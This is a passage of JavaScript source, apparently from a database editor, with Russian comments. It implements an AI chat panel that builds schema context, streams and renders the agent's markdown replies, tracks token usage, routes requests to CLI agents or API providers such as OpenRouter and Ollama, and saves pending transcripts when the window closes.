      if (!dbRelationsCache) { try { await getRelations(); } catch (_) {} }
      if (canceled || dbActiveId !== chatConn) { cleanup(); return; }
      await aiEnsureMeta(st);   // типы/PK/FK для таблиц, которые точно попадут в промпт
      if (canceled || dbActiveId !== chatConn) { cleanup(); return; }
      await aiLoadExtras();     // комментарии и частые значения колонок (один раз на подключение)
      if (canceled || dbActiveId !== chatConn) { cleanup(); return; }
      await aiLoadExtraSchemas(st);   // схемы дополнительных баз, если их подключили к контексту
    } catch (e) {
      cleanup();
      if (isVisible()) aiSyncBusy(host);
      toast('Не удалось подготовить запрос агенту: ' + (e && e.message ? e.message : e), { kind: 'err' });
      return;
    }
    // пока готовили контекст, открыли другую базу/сессию или нажали Стоп
    if (canceled || !isVisible()) { cleanup(); return; }
    asst = { role: 'assistant', text: '', streaming: true }; st.messages.push(asst);
    aiAppendMsg(host, asst);
    const reqId = 'dbai-' + (++aiSeq) + '-' + chatConn; st._reqId = reqId;
    offUsage = lite.dbai.onUsage((d) => { if (d.reqId !== reqId) return; aiAddUsage(st, d.model, d.usage || {}); aiPersist(chatConn); if (isVisible()) aiSyncUsage(host); });
    // поток рисуем markdown'ом (сырой текст с ``` и заголовками читать невозможно), но не чаще
    // раза в STREAM_PAINT_MS — иначе разбор и перерисовка на каждый токен съедают кадры
    const STREAM_PAINT_MS = 120;
    let lastPaint = 0, paintQueued = false;
    const paintStream = () => {
      paintQueued = false; lastPaint = performance.now();
      if (!st._streamEl || !isVisible()) return;
      const log = aiLogEl(host);
      const stick = log ? aiNearBottom(log) : false;
      mdInto(st._streamEl, asst.text);   // незакрытый ``` marked рисует как код — при завершении узел пересоберётся целиком
      if (log && stick) log.scrollTop = log.scrollHeight;
    };
    offData = lite.dbai.onData((d) => {
      if (d.reqId !== reqId) return;
      asst.text += d.chunk || '';
      if (!st._streamEl || !isVisible()) return;
      const since = performance.now() - lastPaint;
      if (since >= STREAM_PAINT_MS) paintStream();
      else if (!paintQueued) { paintQueued = true; setTimeout(paintStream, STREAM_PAINT_MS - since); }
    });
    offDone = lite.dbai.onDone((d) => {
      if (d.reqId !== reqId) return;
      asst.streaming = false; cleanup();
      if (d.aborted && !asst.text.trim()) {
        const idx = st.messages.indexOf(asst);
        if (idx >= 0) st.messages.splice(idx, 1);
        aiPersist(chatConn);
        if (isVisible()) renderAiChat(host);
        return;
      }
      aiPersist(chatConn);
      if (isVisible()) aiRefreshMsg(host, asst);
      if (!isVisible() || d.aborted) return;   // структуру подставляем только в видимый незавершённый диалог
      aiMaybeAutoSchema(host, asst, chatConn, st).catch((e) => toast('Не удалось подставить структуру: ' + (e && e.message ? e.message : e), { kind: 'err' }));
    });
    const onErr = (d) => {
      if (d.reqId !== reqId) return;
      asst.streaming = false;
      const errText = d.error || 'ошибка агента';
      if (!asst.text) asst.text = '⚠️ ' + errText;
      else asst.text += '\n\n⚠️ ' + errText;
      cleanup(); aiPersist(chatConn);
      if (isVisible()) aiRefreshMsg(host, asst);
      toast(d.error || 'Ошибка агента', { kind: 'err' });
    };
    offErr = lite.dbai.onError(onErr);
    const ag = parseAgentId(data.agent);
    if (ag.kind === 'claude' || ag.kind === 'codex' || ag.kind === 'agy') {
      lite.dbai.run(reqId, ag.kind, buildAiPrompt(st), ag.model ? { model: ag.model } : undefined);
      return;
    }
    // API providers (OpenRouter / Ollama / LM Studio). Ошибку настройки отдаём ОБРАБОТЧИКУ: раньше здесь
    // звали offErr — функцию отписки, — и чат навсегда оставался «занят»: спиннер, кнопка «Стоп» без толку.
    const ep = providerEndpoint(ag.kind);
    if (!ep || !ag.model) { onErr({ reqId, error: 'Провайдер не настроен. Откройте «⚙ Настроить модели…».' }); return; }
    if (ag.kind === 'or' && !ep.key) { onErr({ reqId, error: 'Не задан API-ключ OpenRouter (⚙ Настроить модели…).' }); return; }
    lite.dbai.apiRun(reqId, { baseUrl: ep.base, key: ep.key, model: ag.model, messages: buildAiMessages(st), usage: ag.kind === 'or' });
  }

  function refresh() { dbSchema = null; dbColsCache = null; dbObjectsCache = null; metaCache.clear(); dbRelationsCache = null; aiExtrasByConn.clear(); aiExtraSchemaCache.clear(); invalidateTableCaches(); if (dbOpen) renderDbPanel(); }
  document.addEventListener('keydown', (e) => { if (dbOpen && dbActiveId && (e.ctrlKey || e.metaKey) && !e.shiftKey && e.key.toLowerCase() === 'p') { e.preventDefault(); openPalette(); } });
  // Закрытие окна: отложенная (400 мс) запись транскриптов AI-DB иначе терялась вместе с рендерером —
  // последний ответ агента не доезжал до диска, если окно закрыли сразу после него.
  async function confirmClose(proceed) {
    const pending = [...aiSaveTimers.entries()];
    aiSaveTimers.clear();
    for (const [connId, timer] of pending) { clearTimeout(timer); await aiFlush(connId); }
    proceed();
  }
  // Выход из редактора: те же отложенные транскрипты AI-DB дописываем, спрашивать не о чем.
  async function quitCheck() { await confirmClose(() => {}); return []; }
  return { isOpen: () => dbOpen, setOpen: setDbOpen, refresh, openFromContainer, openSqlFromViewer, confirmClose, quitCheck };
}
